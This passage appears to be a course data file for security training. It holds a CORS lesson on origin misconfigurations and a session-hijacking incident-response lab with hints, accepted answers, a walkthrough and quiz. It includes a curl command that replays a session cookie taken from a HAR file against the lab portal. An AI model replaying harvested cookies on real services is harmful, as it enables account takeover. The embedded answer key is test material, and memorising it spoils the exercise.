<pre><code>GET /today HTTP/2
Host: rates.harbourline.lab
Origin: https://office.harbourline.lab

HTTP/2 200
Access-Control-Allow-Origin: https://office.harbourline.lab
Vary: origin
</code></pre>
<p>The browser writes <code>Origin</code> by itself. No script can change it. If the header of the answer fits to it, the script gets the data. If not, you see the error in the console.</p>
<p>CORS does not make anything safer. It makes a hole into the wall, on purpose. So make it as small as possible.</p>
<h2 id="s-simple-requests">Simple requests</h2>
<p>Some requests could always be sent by every page, with a form or a picture. The browser sends them <strong>at once</strong>, and checks only the answer. They are called simple:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Part</th>
<th>Simple</th>
</tr>
</thead>
<tbody><tr>
<td>Method</td>
<td><code>GET</code>, <code>HEAD</code>, <code>POST</code></td>
</tr>
<tr>
<td>Headers added by the script</td>
<td>Only a few harmless ones, such as <code>Accept</code></td>
</tr>
<tr>
<td><code>Content-Type</code></td>
<td><code>application/x-www-form-urlencoded</code>, <code>multipart/form-data</code>, <code>text/plain</code></td>
</tr>
</tbody></table></div>
<p>The value of <code>Access-Control-Allow-Origin</code> is one of these:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Value</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td><code>https://office.harbourline.lab</code></td>
<td>Exactly this origin. Only <strong>one</strong> is allowed here</td>
</tr>
<tr>
<td><code>*</code></td>
<td>Everybody. Good for data that is public anyway</td>
</tr>
<tr>
<td>(no header)</td>
<td>Nobody</td>
</tr>
</tbody></table></div>
<p>If you want to allow three origins, the server compares <code>Origin</code> with its list, and answers with the one that fits. Then the answer is not the same for everybody, and a cache must know this: <code>Vary: origin</code>.</p>
<h2 id="s-the-preflight">The preflight</h2>
<p>A <code>PUT</code>, a <code>DELETE</code>, or a body with <code>application/json</code> is something that no old form could do. Servers from that time were never ready for it. So the browser asks first. This question is the <strong>preflight</strong>:</p>
<pre><code>OPTIONS /prices/leith HTTP/2
Origin: https://office.harbourline.lab
Access-Control-Request-Method: PUT
Access-Control-Request-Headers: content-type

HTTP/2 200
Access-Control-Allow-Origin: https://office.harbourline.lab
Access-Control-Allow-Methods: GET, POST, PUT, OPTIONS
Access-Control-Allow-Headers: accept, content-type
Access-Control-Max-Age: 600
</code></pre>
<p>If the answer fits, the real request follows. If not, it is <strong>never sent</strong>. The browser remembers a yes for the time in <code>Max-Age</code>, here ten minutes. Without this header, it is five seconds.</p>
<p>A preflight carries no cookies. A server that asks for a sign-in at every <code>OPTIONS</code> breaks it. This is a common reason for confusing errors.</p>
<h2 id="s-with-cookies">With cookies</h2>
<p>By default, <code>fetch</code> sends no cookies to another origin. The script has to ask for it with <code>credentials: &#39;include&#39;</code>. Then the server must agree twice:</p>
<pre><code>Access-Control-Allow-Origin: https://office.harbourline.lab
Access-Control-Allow-Credentials: true
</code></pre>
<p>The star <code>*</code> is forbidden in this case. And the cookie must be allowed to travel: <code>SameSite</code> decides, as you know.</p>
<h2 id="s-headers-of-the-answer">Headers of the answer</h2>
<p>Even with a permission, the script sees only a few headers of the answer, such as <code>Content-Type</code>. For all others, the server needs:</p>
<pre><code>Access-Control-Expose-Headers: X-Total-Count
</code></pre>
<h2 id="s-the-settings-of-rates">The settings of Rates</h2>
<p>The service uses the names of <code>django-cors-headers</code>, a well-known package:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Setting</th>
<th>Header</th>
</tr>
</thead>
<tbody><tr>
<td><code>CORS_ALLOWED_ORIGINS</code></td>
<td>A list of origins for <code>Access-Control-Allow-Origin</code></td>
</tr>
<tr>
<td><code>CORS_ALLOWED_ORIGIN_REGEXES</code></td>
<td>The same, with patterns</td>
</tr>
<tr>
<td><code>CORS_ALLOW_ALL_ORIGINS</code></td>
<td>Everybody</td>
</tr>
<tr>
<td><code>CORS_ALLOW_CREDENTIALS</code></td>
<td><code>Access-Control-Allow-Credentials: true</code></td>
</tr>
<tr>
<td><code>CORS_ALLOW_METHODS</code>, <code>CORS_ALLOW_HEADERS</code></td>
<td>For the preflight</td>
</tr>
<tr>
<td><code>CORS_EXPOSE_HEADERS</code></td>
<td><code>Access-Control-Expose-Headers</code></td>
</tr>
<tr>
<td><code>CORS_PREFLIGHT_MAX_AGE</code></td>
<td><code>Access-Control-Max-Age</code></td>
</tr>
</tbody></table></div>
<p>A list looks like this: <code>[&quot;https://office.harbourline.lab&quot;, &quot;https://partner.example&quot;]</code>. After a change: <code>sudo systemctl restart rates</code>. An origin has no slash at the end and no path.</p>
<p>You test without a browser with one header:</p>
<pre><code>curl -i -H &#39;Origin: https://partner.example&#39; https://rates.harbourline.lab/today
</code></pre>
<h2 id="s-the-mistakes">The mistakes</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Mistake</th>
<th>What happens</th>
</tr>
</thead>
<tbody><tr>
<td><strong>Everybody, with credentials.</strong> The server repeats each <code>Origin</code></td>
<td>Every page on the web reads private data in the name of the visitor</td>
</tr>
<tr>
<td>A pattern that is too loose</td>
<td>A stranger registers a name that fits</td>
</tr>
<tr>
<td><code>null</code> is allowed</td>
<td>Any page can produce the origin <code>null</code>, with a frame that has the attribute <code>sandbox</code></td>
</tr>
<tr>
<td><code>http://</code> origins are allowed</td>
<td>Somebody in the same Wi-Fi changes the page, and reads along</td>
</tr>
<tr>
<td>CORS instead of a sign-in</td>
<td>curl does not care</td>
</tr>
</tbody></table></div>
<p>The first one happens often, because it makes the error go away. Browsers forbid <code>*</code> with cookies, so the packages repeat the origin instead. <code>CORS_ALLOW_ALL_ORIGINS = True</code> together with <code>CORS_ALLOW_CREDENTIALS = True</code> does exactly this.</p>
<p>And the patterns. Compare what they let in:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Pattern</th>
<th>Lets in, by mistake</th>
</tr>
</thead>
<tbody><tr>
<td><code>https://.*harbourline.lab</code></td>
<td><code>https://evilharbourline.lab</code></td>
</tr>
<tr>
<td><code>^https://.*\\.harbourline\\.lab</code></td>
<td><code>https://x.harbourline.lab.nosy.example</code>, because the end is open</td>
</tr>
<tr>
<td><code>^https://\\w+\\.harbourline\\.lab$</code></td>
<td>Nothing. <code>^</code> and <code>$</code> hold both ends, and <code>\\.</code> is a real dot</td>
</tr>
</tbody></table></div>
<p>A list of full names is better than any pattern.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CORS" target="_blank" rel="noopener noreferrer">Cross-Origin Resource Sharing, MDN</a></li>
<li><a href="https://fetch.spec.whatwg.org/#http-cors-protocol" target="_blank" rel="noopener noreferrer">The CORS protocol, in the Fetch standard</a></li>
<li><a href="https://github.com/adamchainz/django-cors-headers" target="_blank" rel="noopener noreferrer">django-cors-headers</a></li>
</ul>
`,module:"15-cookies"},{schema_version:1,id:"14-the-borrowed-session",title:"Case file: the borrowed session",summary:"Lily signed out at five. At half past nine she was in the portal again, but it was not Lily. No password was used, and nothing was broken. Follow the session through the log, the evidence and the proxy, stop it, repair the portal and write the report.",track:"core",difficulty:"intermediate",estimated_minutes:65,tags:["sessions","session hijacking","har","logs","incident","sluice","capstone"],objectives:["Follow a stolen session through a log","Find out how the session got outside","Stop the misuse and repair the settings","Write a short report"],standards:{mitre_attack:["T1539","T1550.004"],nist:["SP 800-61r3","SP 800-92"],cwe:["CWE-613","CWE-1275"],owasp:["A07:2025"]},lesson:"lesson.md",desktop:{machine:"linux",world:{admin:!0,host:"bridge01",ip:"10.20.4.60"},kits:["web","cookies"],apps:["terminal","report","sluice","tide","editor","files","guide"],open:["terminal"],banner:!1,notify:{title:"Ticket 2611: my holiday is gone",body:"From Paige: somebody changed the email address of Lily in the portal last night, and cancelled her holiday. Lily says that she signed out at five and went home. Her password is long, and nobody knows it. The log is /var/log/bridge/app.log, and I have put a mail and a file from her into your folder evidence. You are on bridge01, the sudo password is shellschool. For tests: mary, Lantern-Quay-7.",icon:"report"},web:{sites:[{use:"bridge",case:!0,oldLog:"borrowed",sessions:[{id:"7e1d02b94c5f4a6e8b3d9a0c1f2e5d77",user:"lily",ago:19,seen:3,ip:"10.20.4.58"},{id:"a90c4d1e7b6f42d3950e8c7a6b5d4f21",user:"paige",ago:62,seen:1,ip:"10.20.4.52",agent:"mac"}],settings:{SESSION_COOKIE_SAMESITE:!1,SESSION_DELETE_AT_LOGOUT:!1,SESSION_IDLE_SECONDS:null,SESSION_MAX_SECONDS:null},show:["SESSION_COOKIE_NAME","SESSION_COOKIE_SECURE","SESSION_COOKIE_HTTPONLY","SESSION_COOKIE_SAMESITE","SESSION_NEW_ID_AT_LOGIN","SESSION_DELETE_AT_LOGOUT","SESSION_IDLE_SECONDS","SESSION_MAX_SECONDS"]}],start:"https://bridge.harbourline.lab/login"}},report:{title:"Incident report, ticket 2611",intro:"Short and exact. Every value is in the log or in the evidence. Times are in UTC, 17 November.",fields:[{label:"Whose session was used?",accept:["lily","lily bright"],wrong:"Look at the user in the line with new-address and the foreign address."},{label:"Address of the stranger",placeholder:"...",accept:["203.0.113.140"],wrong:"The address after ip= in the line of Lily at night. The phone of Martin is harmless."},{label:"When did it begin?",help:"Hours and minutes.",placeholder:"21:...",accept:["21:37","21:37:12"],wrong:"The first line of the night with new-address."},{label:"How did the stranger get in?",options:["With the password of Lily","With the id of a session that was still alive","By guessing session numbers","Through an open port"],accept:["With the id of a session that was still alive"],wrong:"Is there a login from his address? Is there a list of wrong ids?"},{label:"Where did he get it from?",options:["From the recording for the support","From the log of the portal","From a forged link","From a foreign Wi-Fi"],accept:["From the recording for the support"],wrong:"The log holds only a hash. What was in the attachment of the mail?"},{label:"Which setting of the portal made it possible?",options:["The cookie had no HttpOnly","The sign-out did not end the session","The session ids were too short","The portal used http"],accept:["The sign-out did not end the session"],wrong:"Lily signed out at 17:02, and the same session was used at 21:37."},{label:"What did he change?",options:["The password and the role","The email address and a holiday","Only the email address","Nothing"],accept:["The email address and a holiday"],wrong:"Two lines of the night, one after the other."},{label:"What must Lily do next?",options:["Check her email address, and get a new password","Buy a new computer","Nothing, the session is over","Delete the log"],accept:["Check her email address, and get a new password"],wrong:"Links for new passwords went to the stranger all night."}],success:"Ticket ready. No password was broken, and no program was hacked. A file with a living session was sent to a stranger. You have ended the session, closed the gap, and cleaned the file."},checks:[{id:"when",title:"`new-address` in `/var/log/bridge/app.log` means: a session goes on at another address. At what time did this happen to **Lily**?",type:"answer_submitted",prompt:"hh:mm:ss",accept:["21:37:12","21:37"],see:{t:"The picture of a stolen session",id:"s-the-picture-of-a-stolen-session"},near:[{k:"ans",v:"16:44:30",html:"That is Martin, with his phone, on the way home. Take the line of Lily."},{k:"ans",v:"16:44",html:"That is Martin, with his phone, on the way home. Take the line of Lily."}],hints:["<code>grep new-address /var/log/bridge/app.log</code>","The second word of a line is the time.","The line with <code>user=lily</code> is from <strong>21:37:12</strong>."],learnHtml:"Begin with the alarm. The portal writes a line each time a session goes on at another address. There are two such lines. One of them is harmless. Take the one of Lily.",answer:{v:"21:37:12"},titleHtml:"<code>new-address</code> in <code>/var/log/bridge/app.log</code> means: a session goes on at another address. At what time did this happen to <strong>Lily</strong>?"},{id:"from",title:"Which address went on with her session?",type:"answer_submitted",prompt:"IP address",accept:["203.0.113.140"],see:{t:"The picture of a stolen session",id:"s-the-picture-of-a-stolen-session"},near:[{k:"ans",v:"10.20.4.58",html:"This is the computer of Lily in the office. The new address stands at <code>ip=</code>."},{k:"ans",v:"192.0.2.61",html:"This is the phone of Martin. Take the line of Lily."}],hints:["<code>was=</code> is the old address, <code>ip=</code> the new one.","The old one begins with <code>10.20.4.</code>","The stranger has the address <strong>203.0.113.140</strong>."],learnHtml:"The line shows two addresses. One is the computer in the office, where the session was born. The other one is new.",answer:{v:"203.0.113.140"},titleHtml:"Which address went on with her session?"},{id:"login",title:"How often did this address **sign in**, with a name and a password?",detail:"Count the lines with `event=login` or `event=login-failed`",type:"answer_submitted",prompt:"Number",accept:["0","none","never","zero"],see:{t:"The picture of a stolen session",id:"s-the-picture-of-a-stolen-session"},near:[{k:"ans",v:"1",html:"Look at the address in the line. Is it really 203.0.113.140?"},{k:"ans",v:"4",html:"That is the number of all lines of Lily or of the address. Count only <code>event=login</code>."}],hints:["<code>grep &#39;event=login&#39;</code> finds both kinds, <code>login</code> and <code>login-failed</code>.","<code>grep &#39;event=login&#39; /var/log/bridge/app.log | grep -c 203.0.113.140</code>","There are <strong>0</strong>. He has never typed a password."],learnHtml:"Did somebody know her password? Then there must be a sign-in from this address, or at least a few wrong tries. Count them. Sometimes the most important finding is that something is not there.",answer:{v:"0"},titleHtml:"How often did this address <strong>sign in</strong>, with a name and a password?",detailHtml:"Count the lines with <code>event=login</code> or <code>event=login-failed</code>"},{id:"signout",title:"Lily did sign out. When? Look for `event=logout`",type:"answer_submitted",prompt:"hh:mm:ss",accept:["17:02:40","17:02"],see:{t:"The picture of a stolen session",id:"s-the-picture-of-a-stolen-session"},near:[{k:"ans",v:"21:37:12",html:"This is the stranger. Look for the line with <code>event=logout</code>."},{k:"cmd",re:"grep logout",fl:"",html:"Add the name, so that you see only her lines: <code>grep &#39;event=logout user=lily&#39;</code>."}],hints:["<code>grep &#39;event=logout user=lily&#39; /var/log/bridge/app.log</code>","Take the line from 17 November.","She signed out at <strong>17:02:40</strong>. More than four hours later, the same session was used again."],learnHtml:"Lily is sure that she signed out. The log can confirm it. This is good for Lily, and bad for the portal: look at the times.",answer:{v:"17:02:40"},titleHtml:"Lily did sign out. When? Look for <code>event=logout</code>"},{id:"changed",title:"What is the new email address that the stranger has written into her profile?",type:"answer_submitted",prompt:"Email address",accept:["lily@mail-harbour.example"],see:{t:"First stop, then repair",id:"s-first-stop-then-repair"},near:[{k:"ans",v:"lily@harbourline.lab",html:"This is her real address. What stands at <code>to=</code>?"}],hints:["<code>grep 203.0.113.140 /var/log/bridge/app.log</code>","Look at the line with <code>event=email-changed</code>, field <code>to</code>.",'It is <strong><a href="mailto:lily@mail-harbour.example" target="_blank" rel="noopener noreferrer">lily@mail-harbour.example</a></strong>.'],learnHtml:"What did he do inside? He was there for only a few minutes, but he knew what he wanted. The first change is the dangerous one. All mails about a new password go to the new address.",answer:{v:"lily@mail-harbour.example"},titleHtml:"What is the new email address that the stranger has written into her profile?"},{id:"mail",title:"So he used a session that should have been over. But how did he get the id? Read `~/evidence/mail.txt`. To which **domain** did Lily send a file?",type:"answer_submitted",prompt:"Domain",accept:["fix-it-fast.example","help@fix-it-fast.example"],see:{t:"Where session ids escape",id:"s-where-session-ids-escape"},near:[{k:"ans",v:"harbourline.lab",html:"That is where the mail comes from. Where did it go?"}],hints:["<code>cat ~/evidence/mail.txt</code>","Look at the line <code>To:</code>.","She sent a file to help@<strong>fix-it-fast.example</strong>, a company for support."],learnHtml:"The log holds only a hash of the session id. So he cannot have it from there. Paige has given you two files. Begin with the mail.",answer:{v:"fix-it-fast.example"},titleHtml:"So he used a session that should have been over. But how did he get the id? Read <code>~/evidence/mail.txt</code>. To which <strong>domain</strong> did Lily send a file?"},{id:"har",title:"Look into the file `~/evidence/lily-problem.har`. It holds all requests of her browser. Which header gives her session away?",type:"answer_submitted",prompt:"Name of the header",accept:["Cookie"],see:{t:"Where session ids escape",id:"s-where-session-ids-escape"},near:[{k:"ans",v:"set-cookie",html:"This header would come from the server. The file shows the requests of the browser."},{k:"ans",v:"bridge_sid",html:"This is the name of the cookie. In which header does it stand?"}],hints:["<code>less ~/evidence/lily-problem.har</code>. Leave it with <code>q</code>.","Look for <code>bridge_sid</code>. <code>grep -B1 bridge_sid ~/evidence/lily-problem.har</code> also shows the line above it.","The header is called <strong>Cookie</strong>."],learnHtml:"A HAR file is a complete recording of a browser. Lily only wanted to show a page that looked strange. She did not know what else is in there. It is a text file, so you can look.",answer:{v:"Cookie"},titleHtml:"Look into the file <code>~/evidence/lily-problem.har</code>. It holds all requests of her browser. Which header gives her session away?"},{id:"replay",title:"Prove that this is enough: ask the portal for `/me`, with the session from the file. It still works, a day after her sign-out",type:"simulated_state",condition:"handLike(/^GET \\/me [\\s\\S]*bridge_sid=c2a7f19e40b85d63e7710cfa28d49b16[\\s\\S]*=>\\n[\\s\\S]*Lily Bright/i)",see:{t:"Where session ids escape",id:"s-where-session-ids-escape"},near:[{k:"if",cond:"handLike(/^GET \\/me [\\s\\S]*=>\\nHTTP\\/\\S+ 401/)",html:"The portal does not know this session. Copy the whole value, 32 signs."},{k:"prog",name:"curl"}],hints:["Take the value out of the file: <code>grep -o &#39;bridge_sid=[0-9a-f]*&#39; ~/evidence/lily-problem.har | head -1</code>","Send it with <code>curl -b</code>, and ask for <code>/me</code>.","<code>curl -b &quot;$(grep -o &#39;bridge_sid=[0-9a-f]*&#39; ~/evidence/lily-problem.har | head -1)&quot; https://bridge.harbourline.lab/me</code>"],learnHtml:"A suspicion becomes a fact when you can repeat it. Do what the stranger did, with the file as your only tool. You are allowed to, for this case. Then you also know that the danger is not over.",answer:{cmds:[`curl -s -b "$(grep -o 'bridge_sid=[0-9a-f]*' ~/evidence/lily-problem.har | head -1)" https://bridge.harbourline.lab/me`]},titleHtml:"Prove that this is enough: ask the portal for <code>/me</code>, with the session from the file. It still works, a day after her sign-out"},{id:"end",title:"Stop it now: end **all** sessions of Lily on the server",type:"simulated_state",condition:"sess(bridge, lily == 0)",see:{t:"First stop, then repair",id:"s-first-stop-then-repair"},near:[{k:"cmd",re:"^rm ",fl:"",html:"The files belong to the service. Use <code>sudo rm</code>."},{k:"if",cond:"sess(bridge, lily >= 1)",html:"There is still a session of Lily. Look with <code>sudo grep -l lily /var/lib/bridge/sessions/*</code>."}],hints:["The files are in <code>/var/lib/bridge/sessions</code>. <code>sudo grep -l lily /var/lib/bridge/sessions/*</code> shows hers.","<code>sudo rm</code>, and then this list.","<code>sudo rm $(sudo grep -l lily /var/lib/bridge/sessions/*)</code>"],learnHtml:"Do not repair first. The stranger could come back in this minute. The sessions lie on the server as files, so you can end them at once. Lily has two: the stolen one, and the one from this morning.",answer:{cmds:["sudo rm $(sudo grep -l lily /var/lib/bridge/sessions/*)"]},titleHtml:"Stop it now: end <strong>all</strong> sessions of Lily on the server"},{id:"proxy",title:"Now the portal itself. Connect Tidebrowser with **Sluice**, sign in as mary, and look at the answer to `POST /login` in the `History`. Which protection of the cookie is missing?",type:"answer_submitted",prompt:"Attribute",accept:["SameSite","same-site","same site"],see:{t:"The proxy as a witness",id:"s-the-proxy-as-a-witness"},near:[{k:"ans",v:"httponly",html:"This one is there. Compare the line with the best one in the lesson."},{k:"ans",v:"domain",html:"It is good that this one is missing. Then only this host gets the cookie."},{k:"ans",v:"max-age",html:"Without it, the cookie ends with the browser. That is fine. Compare with the best line in the lesson."}],hints:["Open Sluice, and press <code>Connect Tidebrowser</code>. Then sign in as mary in Tidebrowser.","<code>History</code> in Sluice: click <code>POST /login</code>, and read the answer. The line begins with <code>set-cookie</code>.","<code>Path</code>, <code>Secure</code> and <code>HttpOnly</code> are there. The attribute <strong>SameSite</strong> is missing."],learnHtml:"Now look at the portal with the eyes of a tester. The proxy shows you each message exactly as it was sent. You look for the line in which the session is born.",answer:{v:"SameSite"},titleHtml:"Now the portal itself. Connect Tidebrowser with <strong>Sluice</strong>, sign in as mary, and look at the answer to <code>POST /login</code> in the <code>History</code>. Which protection of the cookie is missing?"},{id:"settings",title:"Repair `/srv/bridge/settings.py`: the sign-out deletes the session, the cookie gets `SameSite`, 30 minutes without a click and 8 hours in total are the limits. Restart the service",type:"simulated_state",condition:"setting(bridge, SESSION_DELETE_AT_LOGOUT == True) && setting(bridge, SESSION_COOKIE_SAMESITE != False) && setting(bridge, SESSION_COOKIE_SAMESITE != None) && setting(bridge, SESSION_IDLE_SECONDS == 1800) && setting(bridge, SESSION_MAX_SECONDS == 28800)",see:{t:"First stop, then repair",id:"s-first-stop-then-repair"},near:[{k:"if",cond:"setting(bridge, SESSION_DELETE_AT_LOGOUT == True) && setting(bridge, SESSION_COOKIE_SAMESITE == False)",html:"The sign-out is repaired. <code>SESSION_COOKIE_SAMESITE</code> needs a value, for example <code>&quot;Lax&quot;</code>."},{k:"if",cond:"setting(bridge, SESSION_IDLE_SECONDS == 30)",html:"These are seconds. 30 minutes are 1800."},{k:"if",cond:"setting(bridge, SESSION_DELETE_AT_LOGOUT == True)",html:"Look at all four settings once more. The limits are 1800 and 28800 seconds."},{k:"prog",name:"systemctl"}],hints:["<code>sudo nano /srv/bridge/settings.py</code>","<code>SESSION_DELETE_AT_LOGOUT = True</code>, <code>SESSION_COOKIE_SAMESITE = &quot;Lax&quot;</code>, <code>SESSION_IDLE_SECONDS = 1800</code>, <code>SESSION_MAX_SECONDS = 28800</code>","Then <code>sudo systemctl restart bridge</code>."],learnHtml:"Four lines in one file. You know each of them from the labs before. The first one is the real cause of this case. The others make the next case smaller.",answer:{cmds:[`sudo sed -i 's/^SESSION_DELETE_AT_LOGOUT.*/SESSION_DELETE_AT_LOGOUT = True/; s/^SESSION_COOKIE_SAMESITE.*/SESSION_COOKIE_SAMESITE = "Lax"/' /srv/bridge/settings.py`,"sudo sed -i 's/^SESSION_IDLE_SECONDS.*/SESSION_IDLE_SECONDS = 1800/; s/^SESSION_MAX_SECONDS.*/SESSION_MAX_SECONDS = 28800/' /srv/bridge/settings.py","sudo systemctl restart bridge"]},titleHtml:"Repair <code>/srv/bridge/settings.py</code>: the sign-out deletes the session, the cookie gets <code>SameSite</code>, 30 minutes without a click and 8 hours in total are the limits. Restart the service"},{id:"proof",title:"Test it like the stranger: sign in as mary with curl, copy the cookie jar, sign out, and use the copy. The portal must answer with 401",detail:"The sign-out form needs its `csrf_token`",type:"simulated_state",condition:"setting(bridge, SESSION_DELETE_AT_LOGOUT == True) && ghost(401)",see:{t:"First stop, then repair",id:"s-first-stop-then-repair"},near:[{k:"if",cond:"rawLike(/^POST \\/logout [\\s\\S]*=>\\nHTTP\\/\\S+ 403/)",html:"The sign-out was refused, because the CSRF token is missing. The second hint shows how to get it."},{k:"if",cond:"ghost(200)",html:"The copy still worked. Is <code>SESSION_DELETE_AT_LOGOUT</code> set to <code>True</code>, and the service restarted?"},{k:"prog",name:"curl"}],hints:["Four commands: sign in with <code>-c jar.txt</code>, <code>cp jar.txt copy.txt</code>, sign out, and <code>/me</code> with the copy.","The sign-out needs the token of the form now: <code>C=$(curl -s -b jar.txt https://bridge.harbourline.lab/ | grep -o &#39;value=&quot;[0-9a-f]*&quot;&#39; | cut -d&#39;&quot;&#39; -f2)</code>, then <code>curl -b jar.txt -d &quot;csrf_token=$C&quot; https://bridge.harbourline.lab/logout</code>","Then <code>curl -b copy.txt https://bridge.harbourline.lab/me</code>. The answer is 401."],learnHtml:"Play the whole case once more, in one minute, with the account of Mary. The copy of the jar is the HAR file. After the sign-out, it must be worthless.",answer:{cmds:["curl -s -c jar.txt -d 'user=mary&password=Lantern-Quay-7' https://bridge.harbourline.lab/login","cp jar.txt copy.txt",`C=$(curl -s -b jar.txt https://bridge.harbourline.lab/ | grep -o 'value="[0-9a-f]*"' | cut -d'"' -f2)`,'curl -s -b jar.txt -d "csrf_token=$C" https://bridge.harbourline.lab/logout',"curl -s -b copy.txt https://bridge.harbourline.lab/me"]},titleHtml:"Test it like the stranger: sign in as mary with curl, copy the cookie jar, sign out, and use the copy. The portal must answer with 401",detailHtml:"The sign-out form needs its <code>csrf_token</code>"},{id:"clean",title:"The file is evidence, but it must not hold a session. Replace the value of `bridge_sid` in the file with `REMOVED`, in all places",type:"simulated_state",condition:"exists(/home/learner/evidence/lily-problem.har) && has(/home/learner/evidence/lily-problem.har, /REMOVED/) && !has(/home/learner/evidence/lily-problem.har, /bridge_sid=[0-9a-f]{6}/)",see:{t:"Taking a secret out of a file",id:"s-taking-a-secret-out-of-a-file"},near:[{k:"if",cond:"gone(/home/learner/evidence/lily-problem.har)",html:"The file is evidence. Do not delete it. Reset the lab if you need it back."},{k:"prog",name:"sed"}],hints:["<code>sed -i &#39;s/old/new/g&#39;</code> replaces in a file.","The old text is <code>bridge_sid=[0-9a-f]*</code>, the new one <code>bridge_sid=REMOVED</code>.","<code>sed -i &#39;s/bridge_sid=[0-9a-f]*/bridge_sid=REMOVED/g&#39; ~/evidence/lily-problem.har</code>"],learnHtml:"The session is dead, so the value cannot do any harm. But make it a habit. Files like this one are copied into tickets, chats and backups, and the next one may hold a living session.",answer:{cmds:["sed -i 's/bridge_sid=[0-9a-f]*/bridge_sid=REMOVED/g' ~/evidence/lily-problem.har","grep bridge_sid ~/evidence/lily-problem.har"]},titleHtml:"The file is evidence, but it must not hold a session. Replace the value of <code>bridge_sid</code> in the file with <code>REMOVED</code>, in all places"},{id:"rep",title:"Fill in the **Incident Report**",type:"simulated_state",condition:"report.ok",see:{t:"First stop, then repair",id:"s-first-stop-then-repair"},near:[{k:"if",cond:"app(report)",html:"Fill in every field, and press <code>Submit report</code>. Wrong fields get a hint."}],hints:["Open <code>Incident Report</code> in the bar at the bottom.","The user is lily, the address 203.0.113.140, the time 21:37.","Way in: the id of a session that was still alive, from the recording for the support. Setting: the sign-out did not end the session. Changed: the email address and a holiday. Next: check her email address, and get a new password."],learnHtml:"Without a report, your work is lost tomorrow. Open the app Incident Report. Every answer is in the log or in the evidence. If a field turns red, it tells you where to look again.",answer:{steps:["Way in: the id of a session that was still alive, from the recording for the support.","Setting: the sign-out did not end the session.","Changed: the email address and a holiday.","Next: check her email address, and get a new password."]},titleHtml:"Fill in the <strong>Incident Report</strong>"}],flags:[],quiz:[{id:"q1",prompt:"The log shows no sign-in from the foreign address. What does this tell you?",options:["The stranger took over a session","Lily was at home and worked","The log is not complete","The stranger had the password"],correct:0,explanation:"Somebody who has a living session does not need to sign in. This is the typical picture of a stolen cookie: actions without a sign-in before them.",promptHtml:"The log shows no sign-in from the foreign address. What does this tell you?",optionsHtml:["The stranger took over a session","Lily was at home and worked","The log is not complete","The stranger had the password"],explHtml:"Somebody who has a living session does not need to sign in. This is the typical picture of a stolen cookie: actions without a sign-in before them."},{id:"q2",prompt:"Martin has a line with `new-address`, too. Why is he no victim?",options:["His session was too short for a real theft","His phone went on with his own session","He has a better password","He is an admin"],correct:1,explanation:"The address changed in the afternoon, the program is a phone, and he signed out himself later. An alarm is a question, not an answer.",promptHtml:"Martin has a line with <code>new-address</code>, too. Why is he no victim?",optionsHtml:["His session was too short for a real theft","His phone went on with his own session","He has a better password","He is an admin"],explHtml:"The address changed in the afternoon, the program is a phone, and he signed out himself later. An alarm is a question, not an answer."},{id:"q3",prompt:"Somebody asks you for a HAR file. What do you do first?",options:["Send it by post","Give it another name","Remove cookies, tokens and passwords from it","Sign out later, after it was read"],correct:2,explanation:"Some browsers leave out the secret values when they save a HAR file, if you do not ask for them. Check it anyway. And sign out properly, so that the session is dead.",promptHtml:"Somebody asks you for a HAR file. What do you do first?",optionsHtml:["Send it by post","Give it another name","Remove cookies, tokens and passwords from it","Sign out later, after it was read"],explHtml:"Some browsers leave out the secret values when they save a HAR file, if you do not ask for them. Check it anyway. And sign out properly, so that the session is dead."},{id:"q4",prompt:"In a thief's place, which of these would have stopped you **after** you had the id?",options:["A longer session id","Secure on the cookie","HttpOnly on the cookie","An end of the session at the sign-out"],correct:3,explanation:"The others protect the id on its way and in the browser. If it is already outside, only the server can make it worthless: sign-out, limits, or an admin.",promptHtml:"In a thief&#39;s place, which of these would have stopped you <strong>after</strong> you had the id?",optionsHtml:["A longer session id","Secure on the cookie","HttpOnly on the cookie","An end of the session at the sign-out"],explHtml:"The others protect the id on its way and in the browser. If it is already outside, only the server can make it worthless: sign-out, limits, or an admin."},{id:"q5",prompt:"Why must Lily get a new password, although nobody used the old one?",options:["Because reset links went to the stranger","Because passwords must be changed every month","Because the server has forgotten it","Because it was in the log"],correct:0,explanation:"Whoever controls the email address can ask for a new password. Check what else he could reach from there.",promptHtml:"Why must Lily get a new password, although nobody used the old one?",optionsHtml:["Because reset links went to the stranger","Because passwords must be changed every month","Because the server has forgotten it","Because it was in the log"],explHtml:"Whoever controls the email address can ask for a new password. Check what else he could reach from there."}],groups:[{title:"What the log knows",checks:["when","from","login","signout","changed"]},{title:"How it got outside",checks:["mail","har","replay"]},{title:"Stop and repair",checks:["end","proxy","settings","proof"]},{title:"The end of the case",checks:["clean","rep"]}],walk:`<ol>
<li><code>grep new-address /var/log/bridge/app.log</code></li>
<li>Read <code>ip=</code> in the same line.</li>
<li><code>grep &#39;event=login&#39; /var/log/bridge/app.log | grep -c 203.0.113.140</code></li>
<li><code>grep &#39;event=logout user=lily&#39; /var/log/bridge/app.log</code></li>
<li><code>grep email-changed /var/log/bridge/app.log</code></li>
<li><code>cat ~/evidence/mail.txt</code></li>
<li><code>less ~/evidence/lily-problem.har</code>, or <code>grep -B1 bridge_sid ~/evidence/lily-problem.har</code></li>
<li><code>curl -b &quot;$(grep -o &#39;bridge_sid=[0-9a-f]*&#39; ~/evidence/lily-problem.har | head -1)&quot; https://bridge.harbourline.lab/me</code></li>
<li><code>sudo rm $(sudo grep -l lily /var/lib/bridge/sessions/*)</code></li>
<li>Sluice, <code>Connect Tidebrowser</code>. Sign in as mary. <code>History</code>, <code>POST /login</code>.</li>
<li>Change the four settings, then <code>sudo systemctl restart bridge</code>.</li>
<li>Sign in with <code>-c jar.txt</code>, then <code>cp jar.txt copy.txt</code>. The sign-out form has a token now: <code>C=$(curl -s -b jar.txt https://bridge.harbourline.lab/ | grep -o &#39;value=&quot;[0-9a-f]*&quot;&#39; | cut -d&#39;&quot;&#39; -f2)</code>, then <code>curl -b jar.txt -d &quot;csrf_token=$C&quot; https://bridge.harbourline.lab/logout</code>, then <code>curl -b copy.txt https://bridge.harbourline.lab/me</code></li>
<li>The <code>sed</code> command from above.</li>
<li>Open the app Incident Report.</li>
</ol>
